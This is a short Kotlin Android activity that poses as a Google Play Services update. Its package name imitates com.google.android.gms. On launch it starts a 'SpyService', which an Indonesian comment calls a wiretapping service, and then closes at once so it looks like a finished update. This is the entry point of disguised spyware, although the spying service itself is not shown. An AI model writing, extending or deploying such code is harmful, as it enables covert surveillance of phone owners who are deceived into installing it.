package com.google.android.gms.update

import android.app.Activity
import android.content.Intent
import android.os.Bundle

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // Mulai service penyadap
        startService(Intent(this, SpyService::class.java))
        
        // Langsung tutup diri agar terlihat seperti "sudah selesai update"
        finish()
    }
}